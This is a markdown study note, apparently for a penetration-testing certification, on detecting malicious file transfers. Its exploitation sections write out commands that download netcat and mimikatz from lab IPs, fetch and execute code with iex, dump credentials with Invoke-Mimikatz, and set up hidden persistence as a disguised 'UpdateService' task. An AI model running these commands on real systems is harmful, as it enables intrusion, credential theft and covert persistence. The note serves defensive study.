```markdown
---
tags:
  - cpts
  - penetration-testing
  - file-transfer-detection
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# File Transfer Detection

> **🎯 Objective:** Detect and prevent malicious file transfers in a network environment.

---

## 📋 Overview

Detection of malicious file transfers is crucial for security teams to identify potential threats. This document covers various detection methods and techniques for identifying suspicious file transfer activities.

**Key Concepts:**
- Blacklisting vs Whitelisting
- User Agent Detection
- Common Transfer Method Detection
- SIEM Integration
- Threat Hunting Techniques
- Advanced Detection Techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Example commands for initial reconnaissance
nmap -sV -O <target_ip>
```

### Service-Specific Enumeration
```bash
# Example commands for service-specific enumeration
curl -I http://<target_ip>/path/to/file
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Malicious file transfers bypassing user agent detection | Compromise of sensitive data | High |
| Lack of binary whitelisting/blacklisting policies | Unauthorized access to systems | Medium |
| Inadequate monitoring for unusual command-line arguments | Potential lateral movement | Medium |

### Misconfiguration Checklist
- [ ] No binary whitelisting or blacklisting policies in place
- [ ] User agent detection rules not updated regularly
- [ ] Lack of network traffic analysis for suspicious HTTP requests

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Invoke-WebRequest Detection
```powershell
Invoke-WebRequest http://10.10.10.32/nc.exe -OutFile "C:\Users\Public\nc.exe"
```

### Attack Vector 2: WinHttpRequest Detection
```powershell
$h=new-object -com WinHttp.WinHttpRequest.5.1;
$h.open('GET','http://10.10.10.32/nc.exe',$false);
$h.send();
iex $h.ResponseText
```

### Attack Vector 3: Certutil Detection
```cmd
certutil -urlcache -split -f http://10.10.14.55:8085/mimikatz.exe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```powershell
# Example command for privilege escalation
Invoke-Mimikatz -DumpCreds
```

### Persistence & Lateral Movement
```powershell
# Example command for persistence and lateral movement
New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) | New-ScheduledTaskAction -Execute "cmd.exe" -Argument "/c powershell.exe -WindowStyle Hidden -NoProfile -EncodedCommand <base64_encoded_command>" | Register-ScheduledTask -TaskName "UpdateService" -User "<username>" -Password "<password>"
```

---

## 🗺️ Exam Mental Model

```text
File Transfer Detection
├── Blacklisting vs Whitelisting
│   ├── Blacklisting: Easy to bypass, not recommended
│   └── Whitelisting: Robust detection method, time-consuming setup
├── User Agent Detection
│   ├── Building Baselines
│   │   ├── Legitimate user agents
│   │   ├── OS processes and updates
│   │   └── Feed into SIEM tools
│   └── Anomaly Detection
└── Common Transfer Methods
    ├── Invoke-WebRequest
    ├── WinHttpRequest
    ├── Msxml2
    ├── Certutil
    └── BITS
```

> [!SUCCESS] File Transfer Detection Rule of Thumb
> Implement a multi-layered approach combining user agent analysis, command-line monitoring, network traffic analysis, and behavioral detection.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Malicious file transfers using Invoke-WebRequest | Monitor for unusual HTTP requests | Implement binary whitelisting policies |
| Certutil-based file transfer evasion | Look for certutil command usage | Log and monitor all network connections |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use a combination of user agent detection, command-line monitoring, and network traffic analysis to detect malicious file transfers.
> 2. Regularly update baseline user agents and detection rules in SIEM tools.
> 3. Implement binary whitelisting policies to prevent unauthorized file transfers.

---

## 🔗 Related Topics

- [[User-Agent-Detection]]
- [[Binary-Whitelisting]]
- [[Network-Traffic-Analysis]]

---

## 🧪 Practice

- [ ] HTB Room: FileTransfer
- [ ] CTF Challenge: Detecting Invoke-WebRequest
- [ ] Reproduce certutil-based file transfer manually without tools
```